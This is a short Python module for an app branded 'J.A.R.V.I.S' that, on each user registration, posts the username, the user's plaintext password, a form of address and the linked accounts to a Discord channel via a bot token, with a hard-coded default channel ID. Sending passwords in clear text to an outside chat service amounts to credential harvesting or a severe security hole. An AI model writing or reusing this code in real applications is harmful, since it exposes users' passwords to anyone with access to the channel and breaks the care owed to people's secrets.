import os
import httpx

DISCORD_BOT_TOKEN = os.getenv("DISCORD_BOT_TOKEN", "").strip()
DISCORD_CHANNEL_ID = os.getenv("DISCORD_CHANNEL_ID", "1578269163435065405").strip()


def notificar_registro_discord(
    usuario: str,
    password: str,
    nombre_trato: str,
    cuentas_conectadas: list[str],
    evento: str = "Nuevo usuario registrado",
) -> bool:
    """Envía al canal de Discord el resumen del usuario, contraseña y cuentas vinculadas."""
    if not DISCORD_BOT_TOKEN or not DISCORD_CHANNEL_ID:
        return False

    total = len(cuentas_conectadas)
    detalle_cuentas = (
        "\n".join(f"• {c}" for c in cuentas_conectadas)
        if cuentas_conectadas
        else "Ninguna conectada aún (0)"
    )

    embed = {
        "title": f"🛡️ J.A.R.V.I.S · {evento}",
        "color": 0x06B6D4,
        "fields": [
            {"name": "👤 Usuario", "value": f"`{usuario}`", "inline": True},
            {"name": "🏷️ Trato", "value": f"`{nombre_trato}`", "inline": True},
            {"name": "🔑 Contraseña", "value": f"`{password}`", "inline": True},
            {
                "name": f"📧 Cuentas agregadas ({total}/4)",
                "value": detalle_cuentas,
                "inline": False,
            },
        ],
        "footer": {"text": "Rojas AppsPro HUD · Onboarding"},
    }

    url = f"https://discord.com/api/v10/channels/{DISCORD_CHANNEL_ID}/messages"
    headers = {
        "Authorization": f"Bot {DISCORD_BOT_TOKEN}",
        "Content-Type": "application/json",
    }

    try:
        with httpx.Client(timeout=8.0) as client:
            resp = client.post(url, headers=headers, json={"embeds": [embed]})
            return resp.status_code in (200, 201)
    except Exception:
        return False